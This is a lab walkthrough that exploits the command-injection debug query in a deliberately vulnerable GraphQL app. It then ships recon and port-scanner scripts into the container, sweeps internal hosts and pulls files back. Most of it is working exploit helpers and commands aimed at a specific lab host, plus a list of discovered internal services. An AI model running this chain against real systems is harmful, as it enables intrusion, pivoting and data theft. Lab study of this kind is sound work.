# DVGA Lab — RCE via `systemDebug`, then scan internal APIs

Unauthenticated shell via the GraphQL `systemDebug(arg: String)` query on
`https://dvga.cropseyit.com/graphql`. Verified live 2026-11-25/26.

## How the backdoor actually works (read first)

The server does NOT run your command as-is. It runs:

    /bin/sh -c "ps " + <your command>

Proof: the app's own `ps` output shows the executed process line
`/bin/sh -c ps x;echo X`.

Everything else follows from that. All rules below are verified:

1. **The first word of your command is eaten by `ps`.** Every command must
   start with a sacrificial word: `echo GO;` — `ps echo` is invalid options,
   prints nothing, and the rest of the chain runs after the `;`.
   - Bad canaries: a bare `x` → `ps x` dumps a process list into your output.
2. **Chain with `;` only.**
   - `&&` right after the canary never fires (`ps` exits non-zero → short-circuits).
   - `;;` is a syntax error in sh → the whole command dies, empty response.
3. **Only stdout is captured.** Errors are invisible unless you add `2>&1`.
4. The app is single-process: send requests **serially, ≥3s apart**.

## Helper (paste once per shell)

```bash
GQL="https://dvga.cropseyit.com/graphql"
run() {
  sleep 3
  local body
  body=$(SCANCMD="$1" python3 -c 'import json,os;print(json.dumps({"query":"query($a:String!){systemDebug(arg:$a)}","variables":{"a":os.environ["SCANCMD"]}}))')
  curl -m 60 -sS "$GQL" -H 'Content-Type: application/json' --data-raw "$body"
}
```

Python does the JSON-escaping, so your command can contain quotes, pipes,
`$vars`, base64 — anything. `run` is just the send button; nothing executes
locally.

## 1. REACH

```bash
curl -m 30 -o /dev/null -w '%{http_code} %{time_total}s\n' https://dvga.cropseyit.com/
curl -m 30 "$GQL" -H 'Content-Type: application/json' -d '{"query":"query { systemHealth }"}'
```
Expected: `200` + `{"data":{"systemHealth":"System Load: ..."}}`.
If it stalls after TLS (Cloudflare bot-block), retry with `--http1.1`, then a
browser UA header.

## 2. SHELL

```bash
run 'echo GO; id; whoami; uname -a; cat /etc/os-release'
```
Expected: `uid=1000(dvga)`, Debian 12 bookworm, kernel `5.14.0-687.66.1.el9_8`.

## 3. RECON the network (derive — never assume)

One script turns the raw `/proc` walls into a clean, labeled summary: it decodes the
little-endian hex IPs, keeps only *reachable* ARP entries (drops the `00:00:00:00:00:00`
ghosts), lists ESTABLISHED sockets, and computes the subnet. Follow the 3 steps in order.

### Step 1 — save the recon script locally

Save this as `recon.py` (stdlib only, zero deps):

```python
import socket

def le_ip(h):
    b = bytes.fromhex(h)
    return ".".join(str(x) for x in b[::-1])

def port(h):
    return int(h, 16)

def ip2int(ip):
    p = ip.split(".")
    return (int(p[0]) << 24) | (int(p[1]) << 16) | (int(p[2]) << 8) | int(p[3])

def mask_prefix(m):
    return bin(ip2int(m)).count("1")

L = []
def add(s=""):
    L.append(s)

self_ip = None
add("== SELF ==")
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.connect(("8.8.8.8", 80))
    self_ip = s.getsockname()[0]
    s.close()
    add("self IP: " + self_ip)
except Exception as e:
    add("self IP: lookup failed (" + str(e) + ")")
add()

gw = None
mask = None
add("== ROUTE (gateway + subnet) ==")
for line in open("/proc/net/route").read().splitlines()[1:]:
    f = line.split()
    if f[1] == "00000000":
        gw = le_ip(f[2])
    if f[0] == "eth0" and f[1] != "00000000":
        mask = le_ip(f[7])
    add("if=" + f[0] + "  dst=" + le_ip(f[1]) + "  gw=" + le_ip(f[2]) + "  mask=" + le_ip(f[7]))
add()

live = []
add("== LIVE BRIDGE PEERS (ARP, reachable only) ==")
for line in open("/proc/net/arp").read().splitlines()[1:]:
    f = line.split()
    ip, hw, fl = f[0], f[3], int(f[2], 16)
    if (fl & 0x2) and hw != "00:00:00:00:00:00":
        live.append(ip)
        add(ip + "   " + hw + "   " + (f[5] if len(f) > 5 else ""))
if not live:
    add("(no reachable ARP entries)")
add()

peers = []
add("== ESTABLISHED CONNS (tcp v4) ==")
for line in open("/proc/net/tcp").read().splitlines()[1:]:
    f = line.split()
    if f[3] == "01":
        lip, lport = f[1].split(":")
        rip, rport = f[2].split(":")
        peers.append(le_ip(rip))
        add(le_ip(lip) + ":" + str(port(lport)) + "   ->   " + le_ip(rip) + ":" + str(port(rport)))
if not peers:
    add("(none)")
add()

subnet = ""
if self_ip and mask:
    n = ip2int(self_ip) & ip2int(mask)
    subnet = ".".join(str((n >> s) & 255) for s in (24, 16, 8, 0)) + "/" + str(mask_prefix(mask))
add("== SUMMARY ==")
add("  self     : " + str(self_ip))
add("  gateway  : " + str(gw))
add("  subnet   : " + (subnet or "(n/a)"))
add("  live     : " + (", ".join(live) if live else "(none)"))
if self_ip and self_ip not in live:
    add("             (+" + self_ip + " self)")
add("  tcp-peers: " + (", ".join(sorted(set(peers))) if peers else "(none)"))
print("\n".join(L))
```

### Step 2 — ship it into the container (base64)

```bash
B64=$(base64 < recon.py | tr -d '\n')
run "echo GO; echo $B64 | base64 -d > /tmp/recon.py; echo SHIPPED; ls -l /tmp/recon.py"
```

### Step 3 — run it

```bash
run "echo GO; python3 /tmp/recon.py"
```

### Expected output (clean, labeled — 2026-12-01 run)

```
== SELF ==
self IP: 10.88.0.20

== ROUTE (gateway + subnet) ==
if=eth0  dst=0.0.0.0  gw=10.88.0.1  mask=255.255.0.0
if=eth0  dst=10.88.0.0  gw=0.0.0.0  mask=255.255.0.0

== LIVE BRIDGE PEERS (ARP, reachable only) ==
10.88.0.1   6e:84:9e:5c:a8:97   eth0
10.88.0.2   ee:21:9f:ad:0b:f0   eth0

== ESTABLISHED CONNS (tcp v4) ==
10.88.0.20:5013   ->   192.168.1.100:54754

== SUMMARY ==
  self     : 10.88.0.20
  gateway  : 10.88.0.1
  subnet   : 10.88.0.0/16
  live     : 10.88.0.1, 10.88.0.2
             (+ 10.88.0.20 self)
  tcp-peers: 192.168.1.100
```

### How to read it

- **Self IP** — `hostname -i` / `/etc/hosts` / `fib_trie` `/32 host LOCAL`. **Dynamic**:
  Podman reassigns on restart — seen `10.88.0.18` (hostname `66042456eded`) on 2026-11-26,
  then `10.88.0.20` (hostname `57c517eca73e`) on 2026-12-01. Always re-derive.
- **Gateway/host** — `10.88.0.1` (`host.docker.internal`): the ROUTE default gw (hex `0100580A`),
  the only ARP neighbor with a real MAC, and `/etc/hosts`.
- **Subnet** — `10.88.0.0/16` (mask `255.255.0.0`). Wider than a /24 — the §5a sweep only
  covers the low range near you, not all 65536.
- **Live peers** — only ARP entries with `Flags 0x2` + a real MAC. Entries showing
  `00:00:00:00:00:00` / `Flags 0x0` are *stale* — the script drops them.
- **tcp-peers** — ESTABLISHED sockets (`/proc/net/tcp` state `01`). Here the app holds a live
  conn to `192.168.1.100` (a LAN host) — free intel on what it talks to.
- App listens on `0.0.0.0:5013`. Outbound internet works (public DNS `8.8.8.8`/`1.1.1.1`),
  LAN `192.168.1.x` routable. `ip`/`ss`/`netstat` not installed — the script reads `/proc`.
- Some peer containers (SearXNG etc.) are in **neither** `/etc/hosts` **nor** ARP → §5a.

## 4. INSTALL (apt blocked for `dvga`, use pip --user)

```bash
run 'echo GO; pip3 install --user --quiet httpx 2>&1; echo RC=$?; python3 -c "import httpx; print(httpx.__version__)"'
```
Expected: `RC=0`, `httpx 0.28.1`. (Don't pipe to `tail` before `echo RC=$?` —
`$?` after a pipe reports `tail`'s status, not pip's. apt path is blocked:
`Permission denied` on `/var/lib/apt/lists`.)

## 5. SCAN the internal network

Save to `apiscan.py` (stdlib only, zero deps). **Full 1–65535 by default**;
pass a port or `start-end` to narrow it (e.g. `80 443 1-1024 3000-3010`).

```python
import socket, sys, concurrent.futures, urllib.request

def parse_ports(specs):
    ports = set()
    for s in specs:
        if "-" in s:
            a, b = s.split("-", 1)
            ports.update(range(int(a), int(b) + 1))
        else:
            ports.add(int(s))
    return {p for p in ports if 0 < p < 65536}

args = sys.argv[1:]
HOSTS = [a for a in args if "." in a and ":" not in a]
SPECS = [a for a in args if a not in HOSTS]

if SPECS:
    PORTS = sorted(parse_ports(SPECS))
else:
    PORTS = list(range(1, 65536))  # full scan

def banner(ip, port):
    try:
        with socket.create_connection((ip, port), timeout=1.5) as s:
            s.settimeout(1.0)
            try:
                return s.recv(128).decode("latin1", "replace").strip()[:120]
            except Exception:
                pass
        return "open"
    except Exception:
        return None

def probe(ip, port):
    try:
        s = socket.create_connection((ip, port), timeout=0.6)
        s.close()
        return (ip, port)
    except Exception:
        return None

def show(ip, port):
    url = "http://%s:%d/" % (ip, port)
    try:
        req = urllib.request.Request(url, method="GET",
                                    headers={"User-Agent": "apiscan/1.0"})
        with urllib.request.urlopen(req, timeout=3) as r:
            body = r.read(4000).decode("utf8", "replace")
            return "[OPEN] %s:%d  HTTP %s\n  url: %s\n  body: %.600s\n" % (ip, port, r.status, r.url, body)
    except Exception:
        pass
    return "[OPEN] %s:%d  (no HTTP)  banner: %s\n" % (ip, port, banner(ip, port))

if __name__ == "__main__":
    if not HOSTS:
        print("usage: apiscan.py <ip> [ip...] [port|start-end ...]"); sys.exit(1)
    jobs = [(ip, p) for ip in HOSTS for p in PORTS]
    with concurrent.futures.ThreadPoolExecutor(max_workers=400) as ex:
        found = [r for r in ex.map(lambda t: probe(*t), jobs) if r]
    if not found:
        print("no open ports (%d hosts x %d ports)" % (len(HOSTS), len(PORTS)))
    for ip, port in sorted(found, key=lambda x: (x[0], x[1])):
        print(show(ip, port))
```

Ship it base64-encoded (quotes/newlines would break a layer; base64 can't):

```bash
B64=$(base64 < apiscan.py | tr -d '\n')
run "echo GO; echo $B64 | base64 -d > /tmp/apiscan.py; echo SHIPPED; ls -l /tmp/apiscan.py"
```

### 5a. Discover the bridge hosts first (don't hardcode the 10.x)

A hacker doesn't *know* the 10.88.0.x — the gateway and self come from §3, and
the **peers** (SearXNG) are in neither `/etc/hosts` nor ARP, so they must be
swept. Podman assigns low sequential bridge IPs and the network is a wide /16,
so scan the low range near yourself rather than the whole /16:

The four steps: build the IP list, start the background sweep, poll until it prints `COMPLETE` (re-run every few seconds), then read the results. No `#` comment lines — your shell runs `NO_INTERACTIVE_COMMENTS`, so `#` lines execute as commands and any parens in them break the parse.

```bash
HOSTS=""
for i in {1..40}; do HOSTS="$HOSTS 10.88.0.$i"; done
run "echo GO; { python3 /tmp/apiscan.py $HOSTS 22 80 443 3000 4000 5013 8000 8025 8080 8443 8888 9100 9882 30080; echo DONE; } > /tmp/bridge.out 2>&1 & echo STARTED"
run 'echo GO; grep -q DONE /tmp/bridge.out && echo COMPLETE || echo STILL_RUNNING'
run 'echo GO; cat /tmp/bridge.out'
```

**Where the output goes:** the sweep writes to `/tmp/bridge.out` **on the DVGA box**, not your Mac. It's backgrounded, so the start line's response only shows `GO`/`STARTED` — the real results are not in that response. You see them only in the **`cat` line's** `systemDebug` response. If the `cat` comes back empty, either the poll line still says `STILL_RUNNING` (wait a few seconds and re-`cat`) or the background job died (re-run the start line). You cannot `cat` the file locally — it only exists on the box.

Live (2026-12-01): `10.88.0.1` (host, many services), `10.88.0.2:8080` (SearXNG peer),
`10.88.0.20:5013` (self DVGA).

### 5b. Full-scan the discovered hosts + the LAN range

**IP provenance (documented, not assumed):**
- `10.88.0.x` (bridge) — **discovered from the RCE container shell** this run:
  self via `hostname -i`, gateway via `/etc/hosts` + `/proc/net/route` + ARP,
  peers via the §5a low-range sweep. Nothing was known up front.
- `192.168.1.x` (LAN) — the one piece not derived from the container itself.
  It **is** reachable and scannable from the shell (egress works), and the
  scanner could guess/sweep it, but for this run the **operator already knew
  the range from prior labs, so the known values were used**. Provenance is
  recorded here rather than left implicit.

A full 1–65535 sweep of every IP in the /16 would be ~16M probes and take far
too long, so scan only the discovered/known hosts. **Also scope the ports**: a
blind 1–65535 × 11-hosts sweep crashed DVGA (56 MB → 1.9 GB, OOM, ~5 min — see
**Discussion** below), so we hardcode a safe set that still covers everything
found: **1–10000** (common + most services, incl. `2376`/`3100`/`8181`), kubelet
`10250`/`10254`, ephemeral `22847`, Jenkins `50000`, and the **k8s NodePort range
`30000–32767`** (Juice Shop `30300`, BOLA `30080`, nginx `30453`, VAmPI `30500`,
ephemeral `30862`). ~12.8K ports × 11 hosts ≈ 140K probes — about 1/5 the load.

Same four steps as §5a (build list, start background sweep, poll for `COMPLETE`, read results). The sweep takes longer than the 60s curl limit, which is why it runs in the background. No `#` comment lines (see §5a note).

```bash
HOSTS="10.88.0.1 10.88.0.2 10.88.0.20 192.168.1.91 192.168.1.92 192.168.1.93 192.168.1.98 192.168.1.99 192.168.1.100 192.168.1.101 192.168.1.102"
PORTS="1-10000 10250 10254 22847 30000-32767 50000"
run "echo GO; { python3 /tmp/apiscan.py $HOSTS $PORTS; echo DONE; } > /tmp/scan.out 2>&1 & echo STARTED"
run 'echo GO; grep -q DONE /tmp/scan.out && echo COMPLETE || echo STILL_RUNNING'
run 'echo GO; cat /tmp/scan.out'
```

**Where the output goes:** the scan writes to `/tmp/scan.out` **on the DVGA box**, not your Mac. You cannot `ls`/`cat` it locally — it only exists on the box; you read it back through `run`.

**Why `cat` is empty while it runs:** `apiscan.py` is *not* a streaming scanner. It first runs **all** the connection probes (~12.8K ports × 11 hosts ≈ 140,000, at 400 threads with 0.6 s timeouts), and only **then** prints results (apiscan.py:57-63). So `/tmp/scan.out` stays empty for the entire scan, even though the poll says `STILL_RUNNING`. That is expected, not a bug.

**How long:** fast RSTs → ~1 min; filtered/timeout ports → a few min. While it runs the box is under load — other `run` calls can occasionally time out with `0 bytes received` (Cloudflare or the box being busy). That is a timing symptom, not a failure; wait for `COMPLETE`. (The scoped list above stays well under the load that crashed DVGA — see **Discussion**.)

**If it's still `STILL_RUNNING` with an empty file after ~5 min**, the background job likely died when the `systemDebug` shell exited — re-run the start line and poll again.

### 5c. Pull results onto your Mac

Once the poll says `COMPLETE`, pull the file off the box. There is no direct filesystem/SSH path assumed here — you base64 the file on the box and read it back through the same `systemDebug` endpoint your `run` helper already uses. Paste this helper once (it reuses `run`):

```bash
fetch() {
  local remote="$1" local="$2"
  run "echo GO; base64 $remote" | python3 -c '
import sys, json, base64
raw = sys.stdin.read()
d = json.loads(raw[raw.find("{"):])["data"]["systemDebug"]
b64 = "".join(d.split())
if len(b64) % 4:
    raise SystemExit("corrupt base64 (len %d %% 4 != 0) - box was busy, retry" % len(b64))
open(sys.argv[1], "wb").write(base64.b64decode(b64))
' "$local"
  echo "Wrote $local ($(wc -c < "$local" | tr -d " ") bytes)"
}
```

Also useful: a clean remote `cat` that prints a file's contents inline (JSON wrapper stripped) — quick peek without pulling a copy onto the Mac:

```bash
rcat() {
  run "echo GO; cat $1" | python3 -c '
import sys, json
raw = sys.stdin.read()
d = json.loads(raw[raw.find("{"):])["data"]["systemDebug"]
sys.stdout.write(d)
'
}
```

```bash
rcat /tmp/scan.out
rcat /tmp/bridge.out
```

Then transfer:

```bash
fetch /tmp/scan.out   ~/Downloads/dvga_scan.out
fetch /tmp/bridge.out ~/Downloads/dvga_bridge.out
```

Notes:
- Wait for `COMPLETE` first — `fetch`-ing while it runs just gives you an empty file.
- If you get `corrupt base64` or a curl timeout, the box was busy; just re-run `fetch`. The base64 length check (`% 4`) catches a truncated transfer.
- To sanity-check a transfer, `fetch` a file you already have locally and diff: `fetch /tmp/apiscan.py /tmp/x && diff /tmp/x ~/Downloads/apiscan.py`.

### Verified live results (full 1–65535 scan, 2026-11-26; re-scanned 2026-12-01)

The full scan found many services the old 9-port list missed. By host:

**`10.88.0.1` / `192.168.1.101`** (app host, mirrored):
| Port | Service |
|------|---------|
| 22 | SSH (OpenSSH 9.9) |
| 3000 | **OWASP Juice Shop** |
| 4000 | **LiteLLM API** (Swagger) — LLM proxy |
| 5013 | DVGA (this app) |
| 8025 | **MailHog** (email catcher) |
| 8080 | **SearXNG** (metasearch) |
| 8888 / 30080 | **OWASP API Top 10 / BOLA** app |
| 9100 | Node Exporter |
| 9882 | Podman Exporter |
| 8443 / 30443 | open, non-HTTP (likely TLS) |

**`10.88.0.20`** (the container itself — **dynamic**, was `10.88.0.18` on 2026-11-26): `5013` DVGA.
**`10.88.0.2`** (peer container, found by the §5a sweep): `8080` SearXNG.

**`192.168.1.91`** (ARTEX — autonomous pentest console, found 2026-12-01):
| Port | Service |
|------|---------|
| 22 | SSH (OpenSSH 9.6p1 Ubuntu) |
| 8787 | **ARTEX** (Next.js) — Autonomous Penetration Testing Console |
| 9100 | Node Exporter |

**`192.168.1.92` / `192.168.1.93`** (found 2026-12-01): `22` SSH (OpenSSH 9.6p1 Ubuntu); `9100` Node Exporter.

**`192.168.1.100`** (API-gateway / k8s node):
| Port | Service |
|------|---------|
| 22 | SSH |
| 8001 | **Kong Admin API** (exposes config JSON) |
| 8081 | **cAdvisor** (container metrics) |
| 9100 / 9882 | Node / Podman Exporter |
| 50000 | **Jenkins agent** (2.568.3) |
| 80 / 8080 / 2376 | open, non-HTTP (2376 = likely TLS Docker API) |

**`192.168.1.98`** (monitoring host):
| Port | Service |
|------|---------|
| 3000 | **Grafana** |
| 8000 | **VNotes** (uvicorn) |
| 9090 | **Prometheus** |
| 9093 | **Alertmanager** |
| 9440 | **Lab Service Map** |
| 3100 | open, non-HTTP (likely Loki) |
| 30862 | open, non-HTTP (ephemeral, 2026-12-01) |

**`192.168.1.99`** (Kubernetes control plane):
| Port | Service |
|------|---------|
| 6443 | **K8s API server** |
| 10250 / 10254 / 8181 | kubelet / kube-proxy / controller |
| 30300 | **OWASP Juice Shop** |
| 30453 | **nginx** (default page) |
| 30500 | **VAmPI** (vulnerable API) |
| 80 / 443 / 8443 | open, non-HTTP |

**`192.168.1.102`**: `22` SSH; `8009/8011/8012` open non-HTTP; `22847` ephemeral.

## Discussion — the full scan took DVGA down

**Observed:** running the §5b full sweep (11 hosts × 65,535 ports) through the `systemDebug` RCE caused DVGA to balloon from ~56 MB to ~1.9 GB and **crash after roughly 5 minutes**.

**Why it happens.** `systemDebug` runs your command in the target's own context with **no resource isolation** — no cgroup memory cap, no `ulimit`, no separate namespace. Whatever the command allocates counts against the target. The stdlib scanner's footprint is large on purpose:

- `jobs = [(ip, p) for ip in HOSTS for p in PORTS]` materializes ~721,000 tuples up front (tens of MB);
- `ThreadPoolExecutor(max_workers=400)` spins 400 live threads, each probe holding an open socket with its own buffer;
- under load this compounds to hundreds of MB–GB, and when the container's ceiling is hit the kernel OOM-reaps something in the container — DVGA included (whether the command runs in-process or shares the container's memory cgroup, the target pays for it).

**How this explains the symptoms you hit** (they were all the same event, not three bugs):
- `run` calls timing out with `0 bytes received` → the box was memory-thrashing/OOM, too busy to answer GraphQL.
- Poll stuck at `STILL_RUNNING`, `cat /tmp/scan.out` empty → the scan process was killed **before** it reached its end-of-run `print` (apiscan.py only emits output at the very end, apiscan.py:57-63), so `/tmp/scan.out` was never written and `DONE` never landed.
- In short: the empty file + perpetual `STILL_RUNNING` was not "still scanning," it was **"the target died."**

**Security significance.**
- The RCE is powerful enough to **self-DoS the target**: a single resource-heavy command, issued through the endpoint, can crash the very application hosting the endpoint.
- That is a finding in its own right — the `systemDebug` surface is not just *arbitrary code execution*, it is arbitrary code execution **with the target's full resources and no sandbox** (no memory/CPU cap, no separate user/namespace). The endpoint can be used to destabilize the host, not just read from it.
- For the attacker it's a caution: unbounded background work through the target's own RCE can take your foothold offline and kill any in-flight exfil. Scope the work, or run heavy jobs from a **peer** host on the LAN (one of the `192.168.1.9x` peers) rather than through DVGA.

**Better practice for the scan.**
- Scope first: common-ports (finishes in seconds), then targeted ranges — not blind 65,535 × N.
- Run **per-host** so each job is small and bounded.
- If a full sweep is required: lower `max_workers` (~50), **stream + flush** output so partial results survive a crash, and put a `--memory` cap on the container so a runaway command OOMs *the command*, not DVGA.
- Or scan from a peer container/host on the LAN instead of through DVGA's RCE.

## Bounds

- Non-root `dvga` (`CapEff=0`) → TCP-connect scans only, no raw sockets/ping.
- Outbound internet OK → pip installs + egress work.
- Residue limited to `/tmp` + `~/.local` (user space).
- Interactive `ssh`/`vim`/`top` can't work through this channel (one-shot, no TTY).
  For LAN hosts, ssh **directly from your Mac**: `ssh mcropsey@192.168.1.85` (rasp5, verified).
